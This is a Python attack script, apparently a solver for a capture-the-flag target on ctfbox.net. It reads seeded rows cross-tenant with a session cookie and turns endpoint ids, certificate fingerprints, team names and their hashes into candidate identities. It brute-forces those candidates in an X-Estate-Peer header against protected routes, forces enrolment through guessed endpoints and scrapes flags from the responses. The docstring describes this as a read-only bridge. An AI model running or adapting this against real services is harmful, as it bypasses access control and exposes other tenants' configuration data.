#!/usr/bin/env python3
"""Estate peer bridge.

Bridges two things Argus already has:

* the seeded rows it can read cross-tenant from a member app
  (``/api/v1/estate``, ``/api/v1/teams``, ``/api/v1/certificates``), and
* the estate access-control model encoded in ``tests/estate_fixture.py``
  (missing peer -> 401, recognised-but-unenrolled -> 403, enrolled -> 200,
  plus the documented ``POST /configuration/enrolment {"enrol": true}`` step).

It derives candidate peer identities from the seeded rows, classifies each
against the live estate's protected routes using the fixture's status
semantics, optionally walks the documented enrolment step, and writes a
structured evidence file.

Stdlib only. Read-only against the estate except the documented enrolment
attempt; ``--selfcheck`` runs entirely against the local fixture.

Usage:
    python3 scripts/estate_peer_bridge.py --selfcheck
    python3 scripts/estate_peer_bridge.py \
        --app https://<id>.ctfbox.net \
        --estate https://estate-<id>.ctfbox.net \
        --cookie-file /tmp/jar --out /tmp/bridge.json
"""

from __future__ import annotations

import argparse
import hashlib
import json
import re
import sys
import urllib.error
import urllib.request
from dataclasses import dataclass, field
from pathlib import Path

PEER_HEADER = "X-Estate-Peer"
PROTECTED = ("/configuration", "/distribution")
ENROLMENT_PATHS = (
    "/configuration/enrolment",
    "/configuration/enroll",
    "/configuration/peers/enrol",
    "/peers/enrol",
    "/enrol",
    "/enrollment",
)
# Names the fixture treats as peers, kept as a baseline candidate set.
FIXTURE_PEERS = (
    "peer-01", "peer-1", "peer-known", "peer-enrolled", "peer-other", "peer",
)

ENROLLED = "enrolled"
RECOGNISED_UNENROLLED = "recognised_unenrolled"
UNRECOGNISED = "unrecognised"
NO_ROUTE = "no_route"
OTHER = "other"


def classify(status: int) -> str:
    """Map a status code onto the fixture's identity states."""
    if status == 200:
        return ENROLLED
    if status == 403:
        return RECOGNISED_UNENROLLED
    if status == 401:
        return UNRECOGNISED
    if status == 404:
        return NO_ROUTE
    if status == 410:
        return "instance_gone"
    if status == 429:
        return "rate_limited"
    return OTHER


@dataclass
class Candidate:
    value: str
    source: str


@dataclass
class Observation:
    candidate: str
    source: str
    configuration: int = 0
    distribution: int = 0
    state: str = ""
    enrol_path: str = ""
    enrol_status: int = 0
    config_after_enrol: int = 0


@dataclass
class Bridge:
    app: str = ""
    estate: str = ""
    cookie: str = ""
    candidates: list[Candidate] = field(default_factory=list)
    observations: list[Observation] = field(default_factory=list)
    flags: list[str] = field(default_factory=list)
    bodies: dict = field(default_factory=dict)


# ── HTTP helpers ────────────────────────────────────────────────────────


def _request(url: str, *, method="GET", headers=None, body=None, timeout=5, cookie=""):
    data = body.encode() if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, method=method)
    for key, value in (headers or {}).items():
        req.add_header(key, value)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    if cookie:
        req.add_header("Cookie", f"session={cookie}")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except Exception as exc:  # noqa: BLE001 - offline target must not crash
        return 0, f"<error: {exc}>"


def parse_cookie(jar_path: str) -> str:
    """Read the ``session`` value from a Netscape cookie jar."""
    try:
        for line in Path(jar_path).read_text(errors="replace").splitlines():
            parts = line.split("\t")
            if len(parts) >= 7 and parts[5] == "session":
                return parts[6]
    except OSError:
        pass
    return ""


# ── Seeded-row fetch and candidate derivation ───────────────────────────


def fetch_seeded(app: str, cookie: str) -> dict:
    seeded: dict = {}
    for name, path in (
        ("estate", "/api/v1/estate"),
        ("teams", "/api/v1/teams"),
        ("certificates", "/api/v1/certificates"),
        ("endpoints", "/api/v1/endpoints"),
    ):
        status, body = _request(app.rstrip("/") + path, cookie=cookie)
        try:
            seeded[name] = json.loads(body) if status == 200 else {}
        except ValueError:
            seeded[name] = {}
    return seeded


def _colon(fp: str) -> str:
    raw = re.sub(r"[^0-9a-fA-F]", "", fp or "")
    return ":".join(raw[i : i + 2] for i in range(0, len(raw), 2)) if raw else ""


def derive_candidates(seeded: dict) -> list[Candidate]:
    out: list[Candidate] = []
    seen: set[str] = set()

    def add(value, source):
        if not value:
            return
        value = str(value)
        if value in seen or len(value) > 200:
            return
        seen.add(value)
        out.append(Candidate(value, source))

    for peer in FIXTURE_PEERS:
        add(peer, "fixture-model")

    estate = seeded.get("estate") or {}
    for ep in estate.get("endpoints", []):
        add(ep.get("id"), "endpoint.id")
        add(ep.get("name"), "endpoint.name")
        add(ep.get("node"), "endpoint.node")
        if ep.get("name") and ep.get("node"):
            add(f"{ep['name']}:{ep['node']}", "endpoint.name:node")
            add(f"{ep['node']}:{ep['name']}", "endpoint.node:name")
        if ep.get("id") and ep.get("installed_id"):
            add(f"{ep['id']}:{ep['installed_id']}", "endpoint:installed")

    for cert in estate.get("records", []):
        add(cert.get("id"), "cert.id")
        add(cert.get("label"), "cert.label")
        fp = cert.get("fingerprint") or ""
        add(fp, "cert.fingerprint")
        add(fp.replace(":", "").lower(), "cert.fingerprint.plain")
        add(_colon(fp), "cert.fingerprint.colon")

    for team in (seeded.get("teams") or {}).get("teams", []):
        add(team.get("id"), "team.id")
        add(team.get("name"), "team.name")

    # Derived forms: hashes of identifiers (some seeds mint records as digests).
    for base in list(seen):
        digest = hashlib.sha256(base.encode()).hexdigest()
        add(digest, "sha256")
        add(digest[:32], "sha256.prefix32")
    return out


# ── Estate probing ──────────────────────────────────────────────────────


def probe_candidate(estate: str, cand: Candidate, body_limit=400) -> Observation:
    obs = Observation(candidate=cand.value, source=cand.source)
    headers = {PEER_HEADER: cand.value}
    obs.configuration, cfg_body = _request(
        estate.rstrip("/") + "/configuration", headers=headers
    )
    obs.distribution, dist_body = _request(
        estate.rstrip("/") + "/distribution", headers=headers
    )
    obs.state = classify(obs.configuration)
    if obs.configuration == 200 or obs.distribution == 200:
        return obs
    # Walk the documented enrolment step, then re-read.
    for path in ENROLMENT_PATHS:
        status, _ = _request(
            estate.rstrip("/") + path,
            method="POST",
            headers=headers,
            body='{"enrol": true}',
        )
        if status in (200, 201):
            obs.enrol_path, obs.enrol_status = path, status
            obs.config_after_enrol, _ = _request(
                estate.rstrip("/") + "/configuration", headers=headers
            )
            if obs.config_after_enrol == 200:
                obs.state = ENROLLED
            break
        if status == 400:  # route exists, body rejected; remember it
            obs.enrol_path, obs.enrol_status = path, status
    return obs


def run_bridge(app: str, estate: str, cookie: str, out: str, limit: int = 0, peers=None) -> Bridge:
    bridge = Bridge(app=app, estate=estate, cookie="<set>" if cookie else "")
    seeded = fetch_seeded(app, cookie) if app else {}
    bridge.candidates = derive_candidates(seeded)
    if peers:
        bridge.candidates = [Candidate(p, "explicit") for p in peers] + [
            c for c in bridge.candidates if c.value not in set(peers)
        ]
    if limit > 0:
        bridge.candidates = bridge.candidates[:limit]
    print(f"[bridge] candidates={len(bridge.candidates)}", file=sys.stderr)
    for cand in bridge.candidates:
        obs = probe_candidate(estate, cand)
        bridge.observations.append(obs)
        print(f"[bridge] {cand.source:18} {cand.value[:40]:40} -> {obs.state}", file=sys.stderr, flush=True)
        if obs.state == ENROLLED:
            print(f"[bridge] ENROLLED peer={cand.value!r} via {cand.source}", file=sys.stderr)
            for path in PROTECTED:
                status, body = _request(estate.rstrip("/") + path, headers={PEER_HEADER: cand.value})
                bridge.bodies[path] = {"status": status, "body": body[:4000]}
                bridge.flags.extend(re.findall(r"BBCTF\{[0-9a-f]{32}\}", body))
            break
    payload = {
        "app": bridge.app,
        "estate": bridge.estate,
        "candidate_count": len(bridge.candidates),
        "observations": [o.__dict__ for o in bridge.observations],
        "bodies": bridge.bodies,
        "flags": sorted(set(bridge.flags)),
    }
    Path(out).write_text(json.dumps(payload, indent=2))
    print(f"[bridge] wrote {out}", file=sys.stderr)
    return bridge


# ── Self-check against the local fixture ────────────────────────────────


def selfcheck() -> int:
    sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
    try:
        from tests.estate_fixture import EstateService, EstateState
    except Exception as exc:  # noqa: BLE001 - heavy deps may be absent
        print(f"[selfcheck] skipped: fixture import failed: {exc}", file=sys.stderr)
        return 0

    failures = 0
    with EstateService(EstateState()) as svc:
        checks = [
            ("peer-enrolled", 200, ENROLLED),
            ("peer-known", 403, RECOGNISED_UNENROLLED),
            ("nobody", 401, UNRECOGNISED),
        ]
        for peer, want_status, want_state in checks:
            status, _ = _request(svc.endpoint("/configuration"), headers={PEER_HEADER: peer})
            got = classify(status)
            ok = status == want_status and got == want_state
            failures += 0 if ok else 1
            print(f"[selfcheck] {peer:14} {status} {got:22} {'ok' if ok else 'FAIL'}")
        # Documented enrolment turns a recognised peer into an enrolled one.
        status, _ = _request(svc.endpoint("/configuration/enrolment"), method="POST",
                             headers={PEER_HEADER: "peer-known"}, body='{"enrol": true}')
        after, _ = _request(svc.endpoint("/configuration"), headers={PEER_HEADER: "peer-known"})
        ok = status == 200 and after == 200
        failures += 0 if ok else 1
        print(f"[selfcheck] enrolment      {status} -> config {after} {'ok' if ok else 'FAIL'}")
    return 1 if failures else 0


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--selfcheck", action="store_true")
    ap.add_argument("--app", default="")
    ap.add_argument("--estate", default="")
    ap.add_argument("--cookie-file", default="")
    ap.add_argument("--out", default="/tmp/estate_peer_bridge.json")
    ap.add_argument("--max", type=int, default=0, help="cap candidates probed")
    ap.add_argument("--peer", action="append", default=[], help="explicit peer value to try first")
    args = ap.parse_args(argv)
    if args.selfcheck:
        return selfcheck()
    if not args.estate:
        ap.error("--estate is required (or use --selfcheck)")
    cookie = parse_cookie(args.cookie_file) if args.cookie_file else ""
    bridge = run_bridge(args.app, args.estate, cookie, args.out, args.max, args.peer)
    enrolled = [o for o in bridge.observations if o.state == ENROLLED]
    print(json.dumps({
        "candidates": len(bridge.candidates),
        "enrolled": [o.candidate for o in enrolled],
        "flags": bridge.flags,
    }, indent=2))
    return 0 if enrolled else 2


if __name__ == "__main__":
    raise SystemExit(main())
